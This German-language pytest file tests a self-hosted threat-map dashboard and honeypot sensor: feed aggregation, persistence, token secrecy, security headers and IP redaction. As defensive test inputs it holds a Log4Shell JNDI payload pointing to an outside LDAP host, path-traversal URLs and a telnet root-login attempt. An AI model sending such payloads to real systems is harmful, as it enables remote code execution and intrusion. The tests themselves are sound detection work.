    assert inhalt(lage)["gesamt"] == 1730  # die alten Daten bleiben stehen


def alle_abrufe(lage):
    return (lage.hole_live, lage.hole_tacho, lage.hole_listen, lage.hole_dataplane, lage.hole_sans, lage.hole_kev,
            lage.hole_circl, lage.hole_epss, lage.hole_ransomware, *([lage.hole_radar] if lage.q_radar else []))


def test_neue_quellen_im_ueberblick(netz):
    lage = a.Lage(GeoErsatz())
    for abruf in alle_abrufe(lage):
        lauf(netz, abruf)
    d = inhalt(lage)
    assert d["trends"]["ssh"][0] == ["smartclass", 151] and d["radar"] is None and d["heimat"] == "CH"
    assert d["sichtungen"] == [["CVE-2024-4577", 0, 675, 78, "PHP-CGI unter Windows"],  # eigene Namen vor denen von OffSeq
                               ["CVE-2025-55182", 0, 373, 127, ""], ["CVE-2021-44228", 2, 0, 0, "Log4j (Log4Shell)"]]
    assert d["cves"]["CVE-2021-44228"] == ["Log4j (Log4Shell)", "", 0, 0.9436, 0.9996]
    assert d["cves"]["CVE-2016-20016"][3:] == [None, None]  # EPSS kennt sie nicht
    assert d["cves"]["CVE-2026-1011"] == ["Firma Ding", "2026-12-10", 1, 0.1, 0.5]  # aus der KEV-Liste
    assert len(d["cves"]) <= 100 and "CVE-2025-55182" in d["cves"]
    assert d["ransomware"] == {"tage": 30, "gesamt": 4, "ohne_land": 1, "laender": {"CH": 2, "US": 1}}
    assert lage.land("CH")["ransomware"] == [2, 1, 2] and lage.land("US")["ransomware"] == [1, 2, 2]
    assert not any(f"Opfer {i}" in json.dumps(d) or f"opfer{i}" in json.dumps(d) for i in range(5))
    circl = [u for u, _ in netz.anfragen if "circl" in u]
    assert len(circl) == 2 and circl[1].endswith("page=2")  # 1500 Meldungen: zwei Seiten, nicht mehr
    vorher, lage.q_epss.ok = len(netz.anfragen), int(time.time())  # ok setzt sonst betreibe()
    assert lauf(netz, lage.hole_epss) is False and len(netz.anfragen) == vorher  # nichts Neues: nicht nochmal fragen
    lage.sichtungen = [*lage.sichtungen, ["CVE-2019-0708", 3, 0, 0, ""]]
    lauf(netz, lage.hole_epss)
    assert "CVE-2019-0708" in netz.anfragen[-1][0]


def test_ablage_uebersteht_neustart(netz, monkeypatch, tmp_path):
    monkeypatch.setattr(a, "ABLAGE", str(tmp_path / "stand"))
    lage = a.Lage(GeoErsatz())
    for abruf in alle_abrufe(lage):
        lauf(netz, abruf)
    lage.q_sans.ok, lage.q_sans.fehler, lage.q_sans.ab = 1, "bremst uns gerade", time.time() + 1800
    lage.sichern()
    neu = a.Lage(GeoErsatz())
    neu.wiederherstellen()
    assert inhalt(neu) == inhalt(lage) and neu.land("CH") == lage.land("CH") and neu.etags == lage.etags
    assert neu.strom == lage.strom and neu.nr == lage.nr and neu.zahlen == lage.zahlen and neu.tacho_ids == lage.tacho_ids
    assert (neu.katalog, neu.epss, neu.epss_gefragt, neu.tag) == (lage.katalog, lage.epss, lage.epss_gefragt, lage.tag)
    assert neu.katalog and neu.q_kev.ab == lage.q_kev.ab
    assert [p.name for p in (tmp_path / "stand").iterdir()] == ["stand.json"]
    assert "Opfer 0" not in (tmp_path / "stand" / "stand.json").read_text("utf-8")

    async def pause(s):
        assert 1700 < s <= 1800  # SANS ist erst in einer halben Stunde wieder dran
        raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    vorher = len(netz.anfragen)
    with pytest.raises(asyncio.CancelledError):
        lauf(netz, lambda c: neu.betreibe(neu.q_sans, neu.hole_sans, c))
    assert len(netz.anfragen) == vorher


@pytest.mark.parametrize("stand", ["", "{halb", "[]", '{"arten": ["anders"]}', '{"arten": null}'])
def test_ablage_unbrauchbar_beginnt_leer(monkeypatch, tmp_path, stand):
    monkeypatch.setattr(a, "ABLAGE", str(tmp_path))
    (tmp_path / "stand.json").write_text(stand)
    lage = a.Lage(GeoErsatz())
    lage.wiederherstellen()
    assert inhalt(lage)["gesamt"] is None and lage.q_sans.ab == 0


def test_ablage_alte_meldungen_fallen_weg(netz, monkeypatch, tmp_path):
    """Gestern geschlossen, heute geöffnet: Die Seite darf nicht die Stunde von gestern abspielen."""
    monkeypatch.setattr(a, "ABLAGE", str(tmp_path))
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_live)
    lage.live_bis -= 86400
    lage.sichern()
    neu = a.Lage(GeoErsatz())
    neu.wiederherstellen()
    assert neu.live_bis is None and neu.live == []


def test_ablage_von_frueher_wird_ergaenzt(netz, monkeypatch, tmp_path):
    """Stand der Fassung davor: Meldungen mit 15 Feldern, kein KEV-Nachschlagewerk."""
    monkeypatch.setattr(a, "ABLAGE", str(tmp_path))
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_tacho)
    lage.sensor_einrichten()
    lage.sensor_melden("7.7.7.7", 8081, "http", "GET /admin")
    lage.sichern()
    stand = json.loads((tmp_path / "stand.json").read_text("utf-8"))
    stand["strom"] = [e[:15] for e in stand["strom"]]
    stand["quellen"]["CISA KEV"] = [1, None, time.time() + 9999]
    stand["etags"][q.CISA] = '"alt"'
    for k in ("katalog", "epss", "epss_gefragt", "sichtungen", "ransomware", "radar", "tag"):
        del stand[k]
    (tmp_path / "stand.json").write_text(json.dumps(stand), "utf-8")
    neu = a.Lage(GeoErsatz())
    neu.wiederherstellen()
    assert neu.strom == lage.strom and neu.strom[-1][15:] == ["Webseite", None, 0]
    assert neu.q_kev.ab == 0 and neu.katalog == {} and neu.ransomware is None and inhalt(neu)["cves"]
    lauf(netz, neu.hole_kev)  # ganz neu, nicht «unverändert»
    assert "if-none-match" not in netz.anfragen[-1][1] and len(neu.katalog) == 120


def test_zu_grosse_antwort_wird_abgebrochen(netz):
    netz.kaputt["cisa"] = httpx.Response(200, content=b"x" * 5000)
    with pytest.raises(ValueError):
        lauf(netz, lambda c: q.hole(c, q.CISA, 4096))


def test_abrufe_verraten_nichts_persoenliches(netz, monkeypatch):
    monkeypatch.setenv("CLOUDFLARE_TOKEN", TOKEN)
    lage = a.Lage(GeoErsatz(), radar=True)
    for abruf in alle_abrufe(lage):
        lauf(netz, abruf)
    assert {k["user-agent"] for _, k in netz.anfragen} == {"angriffsglobus/1.0 (selfhosted)"}
    assert all(u.startswith("https://") for u, _ in netz.anfragen)
    assert {u.split("/")[2] for u, _ in netz.anfragen} == {
        "api.blocklist.de", "api.sicherheitstacho.eu", "lists.blocklist.de", "dataplane.org", "isc.sans.edu", "www.cisa.gov",
        "vulnerability.circl.lu", "api.first.org", "api.ransomware.live", "api.cloudflare.com"}


def test_cloudflare_token_nur_an_cloudflare_und_nirgends_abgelegt(netz, monkeypatch, tmp_path, caplog):
    caplog.set_level(logging.DEBUG)
    datei = tmp_path / "cloudflare-token.txt"
    datei.write_text("\ufeffBearer " + TOKEN + "\r\n", "utf-8")  # so speichert es ein Editor gern: BOM, «Bearer», Zeilenende
    monkeypatch.delenv("CLOUDFLARE_TOKEN", raising=False)
    monkeypatch.setattr(a, "TOKEN_DATEI", str(datei))
    monkeypatch.setattr(a, "ABLAGE", str(tmp_path / "stand"))
    assert a.radar_token() == TOKEN
    lage = a.Lage(GeoErsatz(), radar=True)
    for abruf in alle_abrufe(lage):
        lauf(netz, abruf)
    mit = [u for u, k in netz.anfragen if "authorization" in k]
    assert len(mit) == 2 and all(u.startswith("https://api.cloudflare.com/client/v4/radar/") for u in mit)
    d = inhalt(lage)
    assert d["radar"] == {"tage": 7, "ziele": [["US", 35.5], ["CH", 2.25]], "herkunft": ["DE", "US"]}
    assert lage.land("CH")["ddos"] == [2.25, 2] and lage.land("CH")["ddos_herkunft"] == ["DE", "US"]
    assert lage.land("US")["ddos_herkunft"] == []
    lage.sichern()
    assert TOKEN not in (tmp_path / "stand" / "stand.json").read_text("utf-8") and TOKEN not in json.dumps(d)

    falsch = "falsch_" + "z" * 30  # sieht aus wie ein Token, Cloudflare lehnt ihn ab
    monkeypatch.setenv("CLOUDFLARE_TOKEN", falsch)

    async def pause(s):
        raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    with pytest.raises(asyncio.CancelledError):
        lauf(netz, lambda c: lage.betreibe(lage.q_radar, lage.hole_radar, c))
    assert lage.q_radar.fehler == "Fehler HTTP 403" and inhalt(lage)["radar"] == d["radar"]  # alte Zahlen bleiben
    assert caplog.text and TOKEN not in caplog.text and falsch not in caplog.text


def test_cloudflare_token_lesen(monkeypatch, tmp_path, caplog):
    monkeypatch.delenv("CLOUDFLARE_TOKEN", raising=False)
    monkeypatch.setattr(a, "TOKEN_DATEI", "")
    assert a.radar_token() is None
    monkeypatch.setattr(a, "TOKEN_DATEI", str(tmp_path / "fehlt.txt"))
    assert a.radar_token() is None
    datei = tmp_path / "token.txt"
    monkeypatch.setattr(a, "TOKEN_DATEI", str(datei))
    for inhalt_, erwartet in (("  \n", None), ("Hier kommt mein Token hin\n", False), ("kurz", False), (TOKEN, TOKEN)):
        datei.write_text(inhalt_, "utf-8")
        assert a.radar_token() == erwartet, inhalt_
    datei.write_bytes(b"\xff\xfe" + TOKEN.encode("utf-16-le"))  # als «Unicode» gespeichert
    assert a.radar_token() is False
    assert a.fehlertext(a.KeinToken()) == "Token fehlt oder ist ungültig"

    datei.write_text("geheimer Satz statt Token", "utf-8")  # beim Start: Hinweis, aber nie der Inhalt
    caplog.set_level(logging.INFO)

    async def still(self, quelle, abruf, client):
        await asyncio.Event().wait()
    monkeypatch.setattr(a.q, "Geo", lambda *_: GeoErsatz())
    monkeypatch.setattr(a.Lage, "betreibe", still)
    with TestClient(a.app) as web:
        assert a.app.state.lage.q_radar is None and web.get("/healthz").text == "ok"
    assert str(datei) in caplog.text and "geheimer" not in caplog.text


# ---------- Web ----------

@pytest.fixture
def web(monkeypatch):
    async def still(self, quelle, abruf, client):
        await asyncio.Event().wait()
    monkeypatch.setattr(a.q, "Geo", lambda *_: GeoErsatz())
    monkeypatch.setattr(a.Lage, "betreibe", still)
    with TestClient(a.app) as c:
        yield c


def test_seite_kopfzeilen_und_304(web):
    r = web.get("/")
    assert r.status_code == 200 and "Angriffsglobus" in r.text
    assert "script-src 'self'" in r.headers["content-security-policy"] and "frame-ancestors 'self'" in r.headers["content-security-policy"]
    assert r.headers["x-content-type-options"] == "nosniff" and r.headers["referrer-policy"] == "no-referrer"
    assert r.headers["cross-origin-resource-policy"] == "same-origin" and "camera=()" in r.headers["permissions-policy"]
    assert "server" not in r.headers and "x-robots-tag" not in r.headers
    assert web.get("/", headers={"if-none-match": r.headers["etag"]}).status_code == 304
    r = web.get("/api/lage")
    assert r.json()["gesamt"] is None and r.headers["content-encoding"] == "gzip"


def test_unbekanntes_und_ausbrueche_sind_404(web):
    for pfad in ("/app.py", "/../app.py", "/%2e%2e/app.py", "/static/index.html", "/welt/", "/api/land/XX", "/api/land/../lage/x"):
        assert web.get(pfad).status_code == 404, pfad


def test_gesundheit_meldet_abgestuerzte_aufgabe(web):
    assert web.get("/healthz").text == "ok"

    class Tot:
        def done(self):
            return True

        def get_name(self):
            return "SANS ISC"
    a.app.state.aufgaben = [*a.app.state.aufgaben, Tot()]
    r = web.get("/healthz")
    a.app.state.aufgaben.pop()
    assert r.status_code == 503 and "SANS" in r.text


def test_seite_laedt_nichts_von_aussen():
    """CSP wäre das Netz, das hier ist die Kontrolle davor: keine fremden Skripte, Stile, Schriften oder Bilder."""
    for p in Path(a.STATISCH).rglob("*"):
        if p.suffix in (".html", ".css", ".js"):
            t = p.read_text("utf-8")
            for muster in ('src="http', "src='http", "@import", "url(http", "fetch('http", 'fetch("http', "<style", " style=", "onclick="):
                assert muster not in t, f"{p.name}: {muster}"


def test_seite_laedt_auch_mit_passwort_im_link():
    """Steht ein Passwort davor, verschickt sicher jemand https://name:passwort@… Beim Öffnen erbt jede kurze Adresse den Teil vor
    dem @, und fetch verweigert sie: Der Globus bliebe leer. Darum geht jede Abfrage über HIER."""
    app_js, globus_js = (Path(a.STATISCH, name).read_text("utf-8") for name in ("app.js", "globus.js"))
    abfragen = re.findall(r"\bfetch\((.{0,40})", app_js)
    assert len(abfragen) == 3 and all(ziel.startswith(("HIER + ", "`${HIER}")) for ziel in abfragen), abfragen
    assert "weltLaden(HIER + 'welt/')" in app_js and "HIER = location.origin + " in app_js
    assert all(ziel.startswith("basis + ") for ziel in re.findall(r"\bfetch\((.{0,40})", globus_js))
    for p in Path(a.STATISCH).glob("*.js"):
        assert p.name in ("app.js", "globus.js") or "fetch(" not in p.read_text("utf-8"), p.name


@pytest.mark.parametrize("freunde", [False, True])
def test_seite_passt_zusammen(web, monkeypatch, freunde):
    """Ein vergessenes Modul oder ein umbenannter Knopf, und die Seite bleibt leer. Das fällt auch ohne Browser auf."""
    monkeypatch.setattr(a, "FREUNDE", freunde)
    a.app.state.dateien = a.dateien_laden()
    skripte = {name: web.get("/" + name).text for name in a.app.state.dateien if name.endswith(".js")}
    gibt_her = {name: set(re.findall(r"^export (?:async )?(?:const|function|class) (\w+)", t, re.M))
                | {n for zeile in re.findall(r"^export const (.+);", t, re.M) for n in re.findall(r"(\w+) = ", zeile)}
                for name, t in skripte.items()}
    for name, t in skripte.items():
        for namen, modul in re.findall(r"^import \{ ([^}]+) \} from '\./([\w.]+)';", t, re.M):
            r = web.get("/" + modul)
            assert r.status_code == 200 and r.headers["content-type"].startswith("text/javascript"), f"{name} braucht {modul}"
            assert set(namen.split(", ")) <= gibt_her[modul], f"{name} importiert aus {modul}"
    seite = web.get("/").text
    kennungen = re.findall(r' id="([\w-]+)"', seite)
    assert len(kennungen) == len(set(kennungen))
    gesucht = set(re.findall(r"\$\('([\w-]+)'\)", skripte["app.js"])) | set(re.findall(r"'(i-\w+)'", skripte["app.js"]))
    assert gesucht | set(re.findall(r'href="#([\w-]+)"', seite)) <= set(kennungen)
    assert not re.search(r"(<!--|/\*)/?(voll|freunde)", seite + skripte["app.js"])  # keine Marke übrig, auch keine halbe
    for name in ("index.html", "app.js"):  # fehlte eine zweite Marke, verschwände in der Freunde-Version alles bis zur nächsten
        marken = re.findall(r"(?:<!--|/\*)(/?voll)(?:-->|\*/)", Path(a.STATISCH, name).read_text("utf-8"))
        assert marken == ["voll", "/voll"] * (len(marken) // 2) and marken, name
    assert ("info-sensor" in kennungen) is not freunde and ("Für Freunde" in seite) is freunde


def test_epss_ist_nicht_nach_zwei_stunden_veraltet():
    """FIRST rechnet einmal am Tag neu, darum fragt der Globus nur alle 6 Stunden. Die Seite warnt nach zwei Takten."""
    lage = a.Lage(GeoErsatz())
    assert lage.q_epss.alle == a.STUNDE and lage.q_epss.zustand()["alle"] == 6 * a.STUNDE
    assert all(x.zustand()["alle"] == x.alle for x in lage.quellen if x is not lage.q_epss)


def test_jedes_land_hat_genau_einen_kontinent():
    """Der Filter in app.js. Fehlt ein Land, verschwände es bei jeder Auswahl; stünde es doppelt da, zählte es falsch."""
    skript = Path(a.STATISCH, "app.js").read_text("utf-8")
    kontinente = {name: " ".join(re.findall(r"'([A-Z ]+)'", laender)).split()  # die Listen gehen über mehrere Zeilen
                  for name, laender in re.findall(r"name: '(\w+)', blick: .+?, laender: (.+?) },\n", skript, re.S)}
    assert set(kontinente) == {"Europa", "Asien", "Afrika", "Nordamerika", "Südamerika", "Ozeanien"}
    alle = [cc for laender in kontinente.values() for cc in laender]
    assert len(alle) == len(set(alle)) and all(re.fullmatch("[A-Z]{2}", cc) for cc in alle)
    karte = {land[0] for land in json.loads(Path(a.STATISCH, "welt/laender.json").read_text("utf-8")) if land}
    assert karte - set(alle) == {"AQ"}  # die Antarktis bleibt übrig
    for cc, wo in (("CH", "Europa"), ("RU", "Europa"), ("TR", "Asien"), ("EG", "Afrika"), ("MX", "Nordamerika"), ("BR", "Südamerika"), ("AU", "Ozeanien")):
        assert cc in kontinente[wo]


def test_himmel_tabellen():
    """Ein Tippfehler in den Sterntabellen verschöbe ein Sternbild, ohne dass es jemand merkt."""
    skript = Path(a.STATISCH, "himmel.js").read_text("utf-8")
    sterne = [tuple(map(float, z.split())) for z in re.search(r"const HELLE = `(.+?)`", skript, re.S).group(1).split(",")]
    assert all(len(z) == 4 and 0 <= z[0] < 24 and -90 <= z[1] <= 90 and -1.5 < z[2] < 4.5 and -.3 < z[3] < 1.9 for z in sterne)
    assert len({z[:2] for z in sterne}) == len(sterne)
    assert f"die {len(sterne)} hellsten Sterne" in " ".join(Path(a.STATISCH, "index.html").read_text("utf-8").split())
    orte = {z[:2]: z[2] for z in sterne}
    assert orte[6.752, -16.72] == min(orte.values()) and orte[2.53, 89.26] < 2.1  # Sirius ist der hellste, Polaris steht am Pol
    planeten = set(re.findall(r"^  (\w+): \[", skript, re.M))
    assert planeten == {"Merkur", "Venus", "Mars", "Jupiter", "Saturn", "Uranus", "Neptun"}
    bild = dict(re.findall(r"(\w+): \{ art: (\d)", skript))
    assert set(bild) == planeten | {"Mond"} and sorted(bild.values()) == list("01234567")


def test_ortsnamen_deutsch():
    assert q.STAEDTE["CH", "Zurich"] == "Zürich" and q.STAEDTE["CN", "Beijing"] == "Peking"
    assert all(len(land) == 2 and englisch and deutsch and englisch != deutsch for (land, englisch), deutsch in q.STAEDTE.items())


def test_strom_liefert_nur_neues(web):
    lage = a.app.state.lage
    lage.sensor_einrichten()
    for ip in ("5.1.1.1", "5.1.1.2", "5.1.1.3"):
        lage.sensor_melden(ip, 2222, "ssh", "Programm Go")
    r = web.get("/api/strom", params={"lauf": "", "seit": "0"}).json()
    assert [e[0] for e in r["strom"]] == [1, 2, 3] and r["nr"] == 3 and r["sensor"] is None
    assert r["quelle"]["name"] == "Telekom-Sicherheitstacho"
    lauf_ = str(r["lauf"])
    assert web.get("/api/strom", params={"lauf": lauf_, "seit": "2"}).json()["strom"][0][0] == 3
    assert web.get("/api/strom", params={"lauf": lauf_, "seit": "3"}).json()["strom"] == []
    assert len(web.get("/api/strom", params={"lauf": "123", "seit": "3"}).json()["strom"]) == 3  # anderer Lauf: alles
    assert len(web.get("/api/strom", params={"seit": "keks"}).json()["strom"]) == 3


# ---------- Eigener Sensor ----------

def test_sensor_ports_lesen():
    assert sensor.ports_lesen(" 2222:ssh, 2323:telnet,") == {2222: "ssh", 2323: "telnet"} and sensor.ports_lesen("") == {}
    for falsch in ("2222", "ssh:2222", "70000:ssh", "22:ftp"):
        with pytest.raises(ValueError):
            sensor.ports_lesen(falsch)


def test_sensor_meldet_herkunft_ehrlich():
    lage = a.Lage(GeoErsatz())
    lage.sensor_einrichten()
    assert lage.sensor_ort == [46.8, 8.23, "CH"]
    for ip in ("::ffff:7.7.7.7", "9.9.9.9", "127.0.0.1", "192.168.1.20", "fe80::1%eth0", "keine"):
        lage.sensor_melden(ip, 8081, "http", "GET /admin")
    von = [(e[14], e[6], e[7], e[4] == 46.8) for e in lage.strom]
    assert von == [("7.7.7.7", "RU", "Moskau", False),             # aus dem Internet: echter Bogen
                   ("9.9.9.9", "", "Ort unbekannt", True),          # Ort unbekannt: kein erfundener Bogen
                   ("127.0.0.1", "CH", "dieser Rechner", True), ("192.168.1.20", "CH", "dein Netz", True), ("fe80::1", "CH", "dein Netz", True)]
    e = lage.strom[0]
    assert e[8:13] == [46.8, 8.23, "CH", "Dein Sensor", 2] and e[13] == "Web, Port 8081, GET /admin"
    assert lage.land("RU")["sensor"] == 1 and lage.land("CH") is None  # das eigene Netz zählt nicht als Angreifer


def test_sensor_gespraeche():
    meldungen = []

    async def innen():
        fertig = {}
        for dienst, senden in (("ssh", b"SSH-2.0-Go\r\n"), ("telnet", b"\xff\xfd\x18root\r\ngeheim123\r\n"),
                               ("http", b"GET /cgi-bin/luci?x=\x01 HTTP/1.1\r\nHost: a\r\nAuthorization: Basic eDp5\r\n\r\n")):
            s = sensor.Sensor({0: dienst}, "127.0.0.1", lambda *m: meldungen.append(m))
            await s.starten()
            port = s.offene()[0][0]
            r, w = await asyncio.open_connection("127.0.0.1", port)
            w.write(senden)
            await w.drain()
            fertig[dienst] = await asyncio.wait_for(r.read(), 5)
            w.close()
            for _ in range(50):
                if len(meldungen) == len(fertig):
                    break
                await asyncio.sleep(0.05)
            await s.stoppen()
        return fertig
    antworten = asyncio.run(innen())
    assert antworten["ssh"].startswith(b"SSH-2.0-OpenSSH") and b"Login incorrect" in antworten["telnet"]
    assert antworten["http"].startswith(b"HTTP/1.1 401")
    texte = {m[2]: m[3] for m in meldungen}
    assert texte == {"ssh": "Programm Go", "telnet": "Login als «root» versucht", "http": "GET /cgi-bin/luci?x=, Login versucht"}
    assert all(m[0] == "127.0.0.1" for m in meldungen) and "geheim" not in repr(meldungen)
    roh = {m[2]: m[4] for m in meldungen}  # nur zum Erkennen von Lücken: der Kopf ohne Zugangsdaten
    assert roh == {"ssh": "", "telnet": "", "http": "GET /cgi-bin/luci?x=\x01 HTTP/1.1\nHost: a"}
    assert "eDp5" not in repr(meldungen)


def test_sensor_markiert_wiederholungstaeter_und_luecken(netz):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    lage.sensor_einrichten()
    for ip in ("5.2.0.1", "5.2.0.2", "5.2.10.3", "7.7.7.7"):  # strongips, ssh-Liste, nur Gesamtliste, unbekannt
        lage.sensor_melden(ip, 2222, "ssh", "")
    assert [e[17] for e in lage.strom] == [2, 1, 1, 0] and {e[15] for e in lage.strom} == {"Fernzugriff"}
    lage.sensor_melden("7.7.7.7", 8081, "http", "GET /", "GET / HTTP/1.1\nHost: a\nUser-Agent: ${jndi:ldap://1.2.3.4/a}")
    assert lage.strom[-1][13:] == ["Web, Port 8081, GET /", "7.7.7.7", "Webseite", ["CVE-2021-44228", "Log4j (Log4Shell)"], 0]
    assert "jndi" not in json.dumps(lage.strom)  # die Anfrage selbst wird nicht aufbewahrt


def test_sensor_bremst_einen_einzelnen_scanner():
    s = sensor.Sensor({}, "127.0.0.1", None)
    assert sum(s.darf("5.1.1.1") for _ in range(100)) == sensor.JE_MINUTE and s.darf("5.1.1.2")


def test_sensor_im_dienst(monkeypatch):
    with socket.socket() as frei:
        frei.bind(("127.0.0.1", 0))
        port = frei.getsockname()[1]
    monkeypatch.setattr(a, "SENSOR_PORTS", f"{port}:http")

    async def still(self, quelle, abruf, client):
        await asyncio.Event().wait()
    monkeypatch.setattr(a.q, "Geo", lambda *_: GeoErsatz())
    monkeypatch.setattr(a.Lage, "betreibe", still)
    with TestClient(a.app) as web:
        assert web.get("/api/strom").json()["sensor"] == {"ort": [46.8, 8.23, "CH"], "ports": [[port, "http"]], "nur_hier": True}
        with socket.create_connection(("127.0.0.1", port), 5) as s:
            s.sendall(b"GET /admin HTTP/1.1\r\nHost: a\r\n\r\n")
            assert s.recv(100).startswith(b"HTTP/1.1 401")
        for _ in range(50):
            strom = web.get("/api/strom").json()["strom"]
            if strom:
                break
            time.sleep(0.05)
        assert strom[0][7] == "dieser Rechner" and strom[0][13] == "Web, Port " + str(port) + ", GET /admin"


# ---------- Freunde-Version ----------

ERLAUBT = {"api.blocklist.de", "lists.blocklist.de", "api.sicherheitstacho.eu", "isc.sans.edu", "www.cisa.gov", "api.first.org",
           "vulnerability.circl.lu"}
GESPERRT = re.compile(r"dataplane|ransomware\.live|cloudflare|\bradar\b|dein\w*\s+(eigener\s+)?sensor|dieser rechner|geheimer-kontakt|" + TOKEN,
                      re.I)


class GeoMitAdresse(GeoErsatz):
    def netz(self, ip):
        return "Netz 198.51.100.7"  # eine Adresse, wo niemand eine erwartet


def volle_adressen(text):
    """Alles, was Python als IP-Adresse liest, auch verschlüsselt geschrieben. Mit Absicht anders gesucht als in quellen.py."""
    fertig = []
    for t in (text, unquote(text)):
        for wort in re.findall(r"\d+(?:\.\d+){3}", t) + re.findall(r"(?<![\w:])[0-9a-f]*:[0-9a-f:]*:[0-9a-f]*(?![\w:])", t, re.I):
            with contextlib.suppress(ValueError):
                fertig.append(ipaddress.ip_address(wort))
    return [str(ip) for ip in fertig if not ip.is_unspecified]  # «::» allein steht in jedem Stylesheet


def alle_antworten(web):
    """Was jemand von aussen bekommen kann: Seite, Programm, Daten, Länder, Fehlerseiten"""
    pfade = ["/", "/healthz", "/api/lage", "/api/strom", "/api/strom?lauf=1&seit=2", "/robots.txt", "/stand.json", "/stand-freunde.json"]
    pfade += ["/" + name for name in a.app.state.dateien if name.endswith((".html", ".js", ".css", ".json", ".svg"))]
    pfade += [f"/api/land/{cc}" for cc in ("CH", "RU", "US", "DE", "FR", "CN", "XX", "")]
    return {pfad: web.get(pfad) for pfad in pfade}


@pytest.fixture
def freunde(netz, monkeypatch, tmp_path):
    """Schlimmster Fall: Token, Sensor und Kontakt sind eingestellt, und in der Ablage liegt der volle Stand, einmal auch unter
    dem Namen der Freunde-Version. Überall stecken Adressen. Ergibt eine Funktion, die den Dienst mit oder ohne Abrufe startet."""
    datei = tmp_path / "cloudflare-token.txt"
    datei.write_text(TOKEN, "utf-8")
    ablage = tmp_path / "stand"
    for name, wert in (("ABLAGE", str(ablage)), ("TOKEN_DATEI", str(datei)), ("KONTAKT", "geheimer-kontakt"),
                       ("AGENT", "angriffsglobus/1.0 (geheimer-kontakt)")):
        monkeypatch.setattr(a, name, wert)
    netz.neu[""] += ["5.4.0.5", "2a02:1210:4e5f::1"]  # die erste kennt nur die Telnet-Liste von dataplane.org
    netz.tacho["1"] += [{**netz.tacho["0"][2], "id": f"m{i}", "requestString": wort} for i, wort in enumerate((
        "/a?b=http://45.12.253.13/x", "/a?b=http%3a//45%2E12%2E253%2E14/x", "/a?b=//[2a02:1210:4e5f::2]/x"), 80)]
    netz.kaputt["trends.json"] = httpx.Response(200, json={**TRENDS, "urls": [["/x/45.12.253.15/y", "2026-12-18", 5]],
                                                           "ssh": [["2a02:1210:4e5f::3", "2026-12-18", 5]]})
    voll = a.Lage(GeoErsatz(), radar=True)
    for abruf in (voll.hole_listen, voll.hole_dataplane, *alle_abrufe(voll)):
        lauf(netz, abruf)
    voll.sensor_einrichten()
    for ip in ("5.4.0.5", "127.0.0.1", "2a02:1210:4e5f::4"):
        voll.sensor_melden(ip, 2222, "ssh", "Benutzer chef")
    voll.sichern()
    for text in (json.dumps(inhalt(voll)), json.dumps(voll.strom_ab("", 0)), (ablage / "stand.json").read_text("utf-8")):
        assert GESPERRT.search(text) and {"5.4.0.5", "45.12.253.14"} & set(volle_adressen(text))  # beide Prüfungen greifen
    shutil.copy(ablage / "stand.json", ablage / "stand-freunde.json")
    netz.anfragen.clear()

    with socket.socket() as frei:
        frei.bind(("127.0.0.1", 0))
        port = frei.getsockname()[1]
    oeffnen, fertig = Path.open, []

    def bewacht(pfad, *args, **kw):
        assert pfad.name != datei.name, "Token-Datei gelesen"
        return oeffnen(pfad, *args, **kw)

    async def einmal(self, quelle, abruf, client):
        if starten.abrufen:
            if quelle is self.q_live:  # als wären die 48-Stunden-Listen schon da: Daraus erfährt «live» fehlende Arten
                self.auswertung = a.auswerten(netz.listen, self.geo)
            await abruf(client)
            quelle.ok = int(time.time())
            self.neu()
        fertig.append(quelle.name)
        await asyncio.Event().wait()

    @contextlib.contextmanager
    def starten(abrufen):
        starten.abrufen = abrufen
        fertig.clear()
        with TestClient(a.app) as client:
            for _ in range(200):
                if len(fertig) == len(a.app.state.aufgaben):
                    break
                time.sleep(0.02)
            assert len(fertig) == len(a.app.state.aufgaben)
            with pytest.raises(OSError):  # am Port des Sensors lauscht niemand
                socket.create_connection(("127.0.0.1", port), 0.3)
            yield client
    monkeypatch.setenv("CLOUDFLARE_TOKEN", TOKEN)
    monkeypatch.setattr(a, "SENSOR_PORTS", f"{port}:http")
    monkeypatch.setattr(a, "FREUNDE", True)
    monkeypatch.setattr(Path, "open", bewacht)
    monkeypatch.setattr(a.q, "Geo", lambda *_: GeoMitAdresse())
    monkeypatch.setattr(a.httpx, "AsyncClient", functools.partial(httpx.AsyncClient, transport=httpx.MockTransport(netz)))
    monkeypatch.setattr(a.Lage, "betreibe", einmal)
    return starten


def sauber(web):
    antworten = alle_antworten(web)
    for pfad, r in antworten.items():
        assert not volle_adressen(r.text), pfad
        assert not (m := GESPERRT.search(r.text)), f"{pfad}: {m}"
        assert r.headers["x-robots-tag"] == "noindex, nofollow", pfad
        assert "geheimer-kontakt" not in str(r.headers), pfad
    return antworten


def test_freunde_keine_gesperrte_quelle_und_keine_volle_adresse(freunde, netz, tmp_path):
    voller_stand = (tmp_path / "stand/stand.json").read_bytes()
    with freunde(abrufen=False) as web:  # nur aus der Ablage: Dort liegt bloss Fremdes, also ist noch alles leer
        antworten = sauber(web)
    d = antworten["/api/lage"].json()
    assert not d["live"] and not any(d[k] for k in ("gesamt", "laender", "netze", "kev", "scanner", "sichtungen", "tagesverlauf"))
    assert antworten["/api/strom"].json()["strom"] == [] and antworten["/api/land/CH"].status_code == 404
    assert netz.anfragen == []

    with freunde(abrufen=True) as web:
        antworten = sauber(web)
    d, strom, ch = (antworten[p].json() for p in ("/api/lage", "/api/strom", "/api/land/CH"))
    assert {httpx.URL(u).host for u, _ in netz.anfragen} == ERLAUBT and not any("authorization" in k for _, k in netz.anfragen)
    assert a.app.state.lage.sensor is None and antworten["/healthz"].text == "ok"
    namen = [x["name"] for x in d["quellen"]]
    assert namen == ["blocklist.de", "blocklist.de, 48 Stunden", "SANS ISC", "CISA KEV", "FIRST EPSS", "CIRCL Vulnerability-Lookup"]
    assert strom["quelle"]["name"] == "Telekom-Sicherheitstacho" and "sensor" not in strom
    assert not {"ransomware", "radar", "heimat"} & set(d) and not {"sensor", "ransomware", "ddos", "ddos_herkunft"} & set(ch)
    # Auch gezählt wird nichts Gesperrtes: dieselben Zahlen wie aus blocklist.de allein
    nur_blocklist = a.auswerten(netz.listen, GeoErsatz())
    assert d["gesamt"] == nur_blocklist["gesamt"] and d["laender"] == nur_blocklist["laender"]
